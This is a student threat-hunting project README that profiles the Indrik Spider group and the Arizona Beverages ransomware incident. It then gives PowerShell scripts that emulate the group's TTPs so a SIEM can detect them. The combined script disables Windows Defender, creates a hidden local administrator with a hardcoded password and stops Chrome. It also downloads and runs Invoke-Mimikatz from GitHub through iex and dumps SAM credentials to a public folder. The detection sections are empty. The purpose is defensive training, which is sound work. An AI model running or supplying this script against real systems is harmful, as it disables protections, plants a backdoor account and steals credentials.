# Max Gallagher & Maxwell Berry Final Project: Threat Hunting

## **Deliverable 1: Introduce your threat actor and the specific TTPs you are looking for.  Who are they and what is their attribution and motivation.  Provide an overview of a specific incident attributed to this attacker.**

### Threat Actor: Indrik Spider

### TTPS: 

- User Execution: Malicious File

- Create Admin Account

- Service Stop

- Credential Dumping

### Background Info

Indrik Spider is a Russian cybercrime group that was first uncovered in 2014, they were most well-known for operating the Dridex Malware which is a now a well known trojan and the BitPaymer ransomware. They used Dridex to steal millions of dollars from banks and other organizations up until 2017 when the switched to using BitPaymer. Indrik Spider as a group was motivated purely by financial gain but the generally only targeted organizations instead of specific individuals.

A specific incident that has been attributed to the Indrik Spider group is a ransomware attack on Arazona Beverages in 2019 that locked them out and completely wiped a large chunk of windows computers and servers. In this attack they used Dridex which was delivered through an email attachment which allowed them to spread the ransomware throughout Arazona's network compromising a large variety of different windows devices. This attack prevent Arazona from doing business digitally for multiple days supposedly according to an insider "losing millions of dollars a day in sales". It took Arizona over 2 weeks to rebuild their network after this attack.

Source: https://techcrunch.com/2019/04/02/arizona-beverages-ransomware/

## **Deliverable 2: Create the conditions that generate the telemetry that are associated with at least three of your TTPs.  This could be logs, active processes, strange use of powershell, files, callouts to specific IPs or DNS ,hashes etc…**

-We decided that the best way to perform the TTPs that we picked out from Indrik Spider was through the use of powershell scripting, and then combining the scripts for each step into one large script which would become an executable file that would be hidden as a different program.

-originally we planned on doing it through [Empire]((https://www.kali.org/tools/powershell-empire/#:~:text=On%20the%20PowerShell%20side%2C%20Empire,in%20a%20usability%2Dfocused%20framework.)) which is how they usually went about using PowerShell scripts but we learned that it only was compatible with windows 7 

### Script for Creating an Admin User

```
#The values used in $Username, $Password, $Fullname, and $Description are all able to be changed to whatever you need them to be and realistically full name and description are not really necessary
 
$Username = "Attacker" 
$Password = ConvertTo-SecureString "P@ssw0rd" -AsPlainText -Force
$FullName = "Hacker Man"
$Description = "I AM SCARY BOOOOOO"
$User = New-LocalUser -Name $Username -Password $Password -FullName $FullName -Description $Description
Add-LocalGroupMember -Group "Administrators" -Member $Username


```

Final Culminated Script:

```

#Disables Windows Defender
Set-MpPreference -DisableRealtimeMonitoring $true

#Creates New Admin User
$Username = "Attacker"
$Password = ConvertTo-SecureString "P@ssw0rd" -AsPlainText -Force
$FullName = "Hacker Man"
$Description = "I AM SCARY BOOOOOO"
$User = New-LocalUser -Name $Username -Password $Password -FullName $FullName -Description $Description
Add-LocalGroupMember -Group "Administrators" -Member $Username

# Stops the chrome process
# Get the process ID of Google Chrome
$chromeProcess = Get-Process -Name chrome
# Stop the process
Stop-Process -Id $chromeProcess.Id

#Uses Mimikatz to find the systems credentials and then it exports it to a file that that is public to all users (just in case the user you make has a hard time getting admin)
iex (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/dievus/PowerShellForPentesters/main/Tools/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -Command token::elevate | out-null
Invoke-Mimikatz -Command lsadump::sam | Out-File -FilePath C:\Users\Public\Documents\file.txt

```
## **Deliverable 3: Use your chosen detection tools to identify the host, process, file or activity that flags activity by your chosen threat actor.  Dashboards in wazuh or your selected SIEM are encouraged, alternatively, canned queries with your conditions are fine too.**


## **Deliverable 4: Your demonstration should briefly cover the documentation you've written that documents any client modifications (example, enabling powershell logging), agent deployment and configuration, server monitoring configuration.**

